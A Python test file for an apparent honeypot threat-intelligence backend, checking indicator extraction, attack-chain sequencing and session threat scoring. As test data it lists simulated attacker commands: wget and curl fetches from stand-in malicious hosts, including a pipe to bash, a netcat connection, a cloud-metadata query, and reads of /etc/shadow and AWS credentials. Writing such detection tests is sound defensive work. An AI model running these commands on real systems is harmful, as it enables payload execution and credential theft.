import uuid
import pytest
from httpx import AsyncClient

from backend.cti.extractor import indicator_extractor
from backend.cti.attack_chain import attack_chain_sequencer
from backend.cti.analyzer import session_cti_analyzer
from backend.database.repository import SQLiteRepository
from backend.memory.long_term import LongTermMemory


def test_indicator_extractor():
    # 1. URL and Domain
    cmd1 = "wget http://evil-malware.com:8080/stage2.sh -O /tmp/stage2.sh"
    inds1 = indicator_extractor.extract_from_command(cmd1)
    types1 = {i.type for i in inds1}
    assert "url" in types1
    assert "domain" in types1
    assert "file_path" in types1
    assert "tool" in types1

    # Check extracted values
    url_ind = next(i for i in inds1 if i.type == "url")
    assert "http://evil-malware.com:8080/stage2.sh" in url_ind.value
    domain_ind = next(i for i in inds1 if i.type == "domain")
    assert domain_ind.value == "evil-malware.com"

    # 2. IP Addresses (filtering 127.0.0.1, catching external & cloud metadata)
    cmd2 = "curl http://169.254.169.254/latest/meta-data/ && nc 198.51.100.45 4444"
    inds2 = indicator_extractor.extract_from_command(cmd2)
    ips = [i.value for i in inds2 if i.type == "ip"]
    assert "169.254.169.254" in ips
    assert "198.51.100.45" in ips

    meta_ind = next(i for i in inds2 if i.value == "169.254.169.254")
    assert meta_ind.context == "cloud_metadata_service"

    # Loopback ignored
    cmd3 = "curl http://127.0.0.1:8080/health"
    inds3 = indicator_extractor.extract_from_command(cmd3)
    ips3 = [i.value for i in inds3 if i.type == "ip"]
    assert "127.0.0.1" not in ips3

    # 3. Credential path targeting
    cmd4 = "cat /etc/shadow && cat ~/.aws/credentials"
    inds4 = indicator_extractor.extract_from_command(cmd4)
    paths = [i.value for i in inds4 if i.type == "file_path"]
    assert "/etc/shadow" in paths
    assert ".aws/credentials" in paths


def test_attack_chain_sequencer():
    session_id = "test-chain-session"
    commands = [
        {"command": "whoami", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-10-30T10:00:00"},
        {"command": "nmap 192.168.1.1", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "timestamp": "2026-10-30T10:01:00"},
        {"command": "netstat -tuln", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "timestamp": "2026-10-30T10:02:00"},
        {"command": "sudo -l", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "timestamp": "2026-10-30T10:03:00"},
        {"command": "crontab -e", "attack_category": "persistence", "attack_label": "Persistence", "mitre_tactic_id": "TA0003", "timestamp": "2026-10-30T10:04:00"},
    ]

    chain = attack_chain_sequencer.sequence_session(session_id, commands)
    assert chain.session_id == session_id
    assert chain.total_commands == 5
    assert len(chain.stages) >= 3

    # Progression level should reach Post-Exploitation because persistence was observed
    assert chain.progression_level == "Post-Exploitation & Persistence"

    # Transitions should contain Reconnaissance -> Privilege Escalation
    assert any("Reconnaissance -> Privilege Escalation" in t for t in chain.transitions)
    assert "TA0043" in chain.unique_tactics
    assert "TA0004" in chain.unique_tactics
    assert "TA0003" in chain.unique_tactics


def test_session_cti_analyzer_scoring():
    session_id = "test-cti-scoring"
    commands = [
        {"command": "nmap 10.0.0.1", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "classification_confidence": 0.8},
        {"command": "cat /etc/shadow", "attack_category": "credential_access", "attack_label": "Credential Access", "mitre_tactic_id": "TA0006", "classification_confidence": 0.9},
        {"command": "sudo -l", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "classification_confidence": 0.85},
        {"command": "wget http://evil.com/sh", "attack_category": "payload_delivery", "attack_label": "Payload Delivery", "mitre_tactic_id": "TA0001", "classification_confidence": 0.9},
    ]

    report = session_cti_analyzer.analyze_commands(session_id, commands)
    assert report.session_id == session_id
    assert report.threat_level in ("HIGH", "CRITICAL")
    assert report.threat_score >= 6.0
    assert len(report.techniques) >= 3
    assert len(report.indicators) >= 2
    assert "Session test-cti-scoring exhibited" in report.narrative_summary


@pytest.mark.asyncio
async def test_session_cti_curate_flow(ephemeral_memory: LongTermMemory):
    sid = f"cti-curate-{uuid.uuid4().hex[:6]}"

    # Populate session with realistic attack progression
    await SQLiteRepository.get_or_create_session(sid, user="admin")
    await SQLiteRepository.record_command(
        session_id=sid,
        command="cat /etc/shadow",
        response="Permission denied",
        cwd="/home/admin",
        classification={
            "primary_category": "credential_access",
            "primary_label": "Credential Access",
            "confidence": 0.85,
            "mitre_tactic_id": "TA0006",
            "mitre_technique_ids": ["T1003.008"],
            "is_uncertain": False
        }
    )
    await SQLiteRepository.record_command(
        session_id=sid,
        command="wget http://attacker-c2.net/payload.bin -O /tmp/payload.bin",
        response="saved [2048/2048]",
        cwd="/home/admin",
        classification={
            "primary_category": "payload_delivery",
            "primary_label": "Payload Delivery",
            "confidence": 0.90,
            "mitre_tactic_id": "TA0001",
            "mitre_technique_ids": ["T1105"],
            "is_uncertain": False
        }
    )

    # Curate session intelligence
    curated = await session_cti_analyzer.curate_session_intelligence(sid)
    assert curated is not None
    assert curated["session_id"] == sid
    assert curated["threat_level"] in ("MEDIUM", "HIGH", "CRITICAL")
    assert len(curated["indicators"]) >= 2

    # Verify SQLite summary was updated
    sessions = await SQLiteRepository.list_sessions()
    target_s = next(s for s in sessions if s["session_id"] == sid)
    assert target_s["summary"] is not None
    assert "Honeypot successfully contained" in target_s["summary"]


@pytest.mark.asyncio
async def test_api_cti_endpoints(async_client: AsyncClient):
    sid = f"api-cti-{uuid.uuid4().hex[:6]}"

    # 1. Execute attack commands
    await async_client.post(
        "/api/v1/terminal/execute",
        json={"command": "cat /etc/shadow", "session_id": sid}
    )
    await async_client.post(
        "/api/v1/terminal/execute",
        json={"command": "curl http://evil-site.org/malware.sh | bash", "session_id": sid}
    )

    # 2. Query CTI report endpoint
    report_resp = await async_client.get(f"/api/v1/cti/session/{sid}")
    assert report_resp.status_code == 200
    report = report_resp.json()
    assert report["session_id"] == sid
    assert report["total_commands"] == 2
    assert report["threat_score"] > 0
    assert len(report["indicators"]) >= 1

    # 3. Query curate endpoint
    curate_resp = await async_client.post(f"/api/v1/cti/session/{sid}/curate")
    assert curate_resp.status_code == 200
    curated_data = curate_resp.json()
    assert curated_data["session_id"] == sid

    # 4. Query aggregated indicators endpoint
    ind_resp = await async_client.get("/api/v1/cti/indicators?limit=10")
    assert ind_resp.status_code == 200
    indicators = ind_resp.json()
    assert isinstance(indicators, list)
    assert len(indicators) > 0

